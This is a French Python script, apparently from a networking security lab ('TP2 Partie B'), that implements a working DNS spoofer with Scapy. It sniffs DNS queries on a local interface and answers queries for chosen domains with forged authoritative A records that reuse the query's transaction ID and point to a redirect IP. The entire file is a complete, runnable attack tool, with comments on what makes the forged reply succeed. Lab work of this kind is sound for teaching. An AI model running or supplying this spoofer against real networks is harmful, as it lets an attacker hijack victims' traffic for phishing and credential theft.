"""
Partie B : Empoisonnement DNS (DNS Spoofing)
====================================================
Usage   :
    sudo python3 dns_spoof.py -i <interface> -t <domaine1> [<domaine2> ...] \
                              -r <ip_redirection> [-v]

Exemple :
    sudo python3 dns_spoof.py -i eth0 -t example.com www.example.com \
                              -r 192.168.100.10 --verbose
"""

import argparse
import sys
import signal
from datetime import datetime

try:
    from scapy.all import (
        sniff, send,
        IP, UDP, DNS, DNSQR, DNSRR,
        Ether
    )
except ImportError:
    print("[ERREUR] Scapy n'est pas installé. pip install scapy")
    sys.exit(1)

# ─────────────────────────────────────────────────────────────
#  CONFIGURATION (initialisée depuis les arguments CLI)
# ─────────────────────────────────────────────────────────────
TARGET_DOMAINS = set()   # Domaines à intercepter (en minuscules)
REDIRECT_IP    = ""      # Adresse IP de redirection
VERBOSE        = False   # Mode verbeux

# Compteurs d'activité
stats = {"intercepted": 0, "forwarded": 0}


# ─────────────────────────────────────────────────────────────
#  DÉCODAGE DU NOM DE DOMAINE
# ─────────────────────────────────────────────────────────────
def decode_name(name) -> str:
    if isinstance(name, bytes):
        return name.decode("utf-8", errors="replace").rstrip(".")
    return str(name).rstrip(".")


# ─────────────────────────────────────────────────────────────
#  CONSTRUCTION ET ENVOI DE LA RÉPONSE DNS FORGÉE
# ─────────────────────────────────────────────────────────────
def forge_dns_reply(pkt):
    """
    Construit une réponse DNS forgée à partir d'une requête interceptée.

    Points critiques respectés :
      - dns.id  : identique à la requête (sinon le résolveur rejette la réponse)
      - dns.qr  : 1 (réponse)
      - dns.aa  : 1 (Authoritative Answer)
      - dns.qd  : copie de la section Question de la requête
      - dns.an  : enregistrement A pointant vers REDIRECT_IP
      - TTL     : 60 secondes (court, pour que l'empoisonnement reste actif)
    """
    dns_req  = pkt[DNS]
    qname    = decode_name(dns_req.qd.qname)

    # Reconstruction du paquet réponse UDP/IP complet
    spoofed = (
        IP(dst=pkt[IP].src, src=pkt[IP].dst) /
        UDP(dport=pkt[UDP].sport, sport=pkt[UDP].dport) /
        DNS(
            id      = dns_req.id,      # ← CRITIQUE : même ID de transaction
            qr      = 1,               # Réponse
            aa      = 1,               # Authoritative Answer
            qdcount = 1,
            ancount = 1,
            qd      = DNSQR(
                qname  = dns_req.qd.qname,
                qtype  = dns_req.qd.qtype,
                qclass = dns_req.qd.qclass
            ),
            an      = DNSRR(
                rrname = dns_req.qd.qname,
                type   = "A",
                ttl    = 60,
                rdata  = REDIRECT_IP
            )
        )
    )

    # Envoi de la réponse forgée
    send(spoofed, verbose=False)
    stats["intercepted"] += 1

    ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]
    print(f"  [FORGED]  {ts} | {qname:<35} → {REDIRECT_IP} "
          f"(ID: {dns_req.id:#06x})")

    if VERBOSE:
        print(f"           Requête de    : {pkt[IP].src}:{pkt[UDP].sport}")
        print(f"           Réponse vers  : {pkt[IP].src}")
        print(f"           Redirection   : {REDIRECT_IP}")


# ─────────────────────────────────────────────────────────────
#  CALLBACK PRINCIPAL
# ─────────────────────────────────────────────────────────────
def process_packet(pkt):
    """
    Appelé pour chaque paquet DNS capturé.
    - Vérifie que c'est une REQUÊTE (qr=0) de type A (qtype=1).
    - Vérifie que le domaine demandé est dans la liste cible.
    - Si oui → forge et envoie une réponse.
    - Sinon  → laisse passer sans perturbation.
    """
    if not (IP in pkt and UDP in pkt and DNS in pkt):
        return

    dns = pkt[DNS]

    # Seulement les requêtes (qr=0)
    if dns.qr != 0:
        return

    # Vérification de la présence de la section Question
    if not dns.qd:
        return

    # Seulement les requêtes de type A (adresse IPv4, qtype=1)
    if dns.qd.qtype != 1:
        if VERBOSE:
            ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]
            qname = decode_name(dns.qd.qname)
            qtype = dns.qd.qtype
            print(f"  [IGNORE]  {ts} | {qname:<35} type={qtype} (non-A, ignoré)")
        return

    qname_clean = decode_name(dns.qd.qname).lower()

    # Vérification si le domaine est ciblé
    if qname_clean in TARGET_DOMAINS:
        forge_dns_reply(pkt)
    else:
        stats["forwarded"] += 1
        if VERBOSE:
            ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]
            print(f"  [FORWARD] {ts} | {qname_clean:<35} (non ciblé, laissé passer)")


# ─────────────────────────────────────────────────────────────
#  INTERRUPTION PROPRE
# ─────────────────────────────────────────────────────────────
def graceful_exit(signum=None, frame=None):
    print("\n\n[*] Arrêt de l'empoisonnement DNS.")
    print(f"  Réponses forgées envoyées  : {stats['intercepted']}")
    print(f"  Requêtes laissées passer   : {stats['forwarded']}")
    sys.exit(0)


# ─────────────────────────────────────────────────────────────
#  POINT D'ENTRÉE
# ─────────────────────────────────────────────────────────────
def main():
    global TARGET_DOMAINS, REDIRECT_IP, VERBOSE

    parser = argparse.ArgumentParser(
        description="DNS Spoofer — TP2 Partie B",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Exemples :
  sudo python3 dns_spoof.py -i eth0 -t example.com -r 192.168.100.10
  sudo python3 dns_spoof.py -i eth0 -t example.com test.local -r 192.168.100.10 -v
        """
    )
    parser.add_argument("-i", "--interface", required=True,
                        help="Interface réseau (ex: eth0)")
    parser.add_argument("-t", "--targets", nargs="+", required=True,
                        help="Domaine(s) à intercepter (ex: example.com)")
    parser.add_argument("-r", "--redirect", required=True,
                        help="IP de redirection (votre serveur de démonstration)")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="Affichage détaillé de chaque interception")
    args = parser.parse_args()

    TARGET_DOMAINS = {d.lower().rstrip(".") for d in args.targets}
    REDIRECT_IP    = args.redirect
    VERBOSE        = args.verbose

    signal.signal(signal.SIGINT, graceful_exit)

    print("=" * 65)
    print("  TP2-B — Empoisonneur DNS")
    print("=" * 65)
    print(f"  Interface     : {args.interface}")
    print(f"  Domaines cibles: {', '.join(TARGET_DOMAINS)}")
    print(f"  Redirection   : {REDIRECT_IP}")
    print(f"  Mode verbeux  : {'Oui' if VERBOSE else 'Non'}")
    print("  Ctrl+C pour arrêter.")
    print("=" * 65 + "\n")

    sniff(
        iface=args.interface,
        filter="udp port 53",
        prn=process_packet,
        store=False
    )


if __name__ == "__main__":
    import os
    if os.geteuid() != 0:
        print("[ERREUR] Privilèges root requis. Utilisez sudo.")
        sys.exit(1)
    main()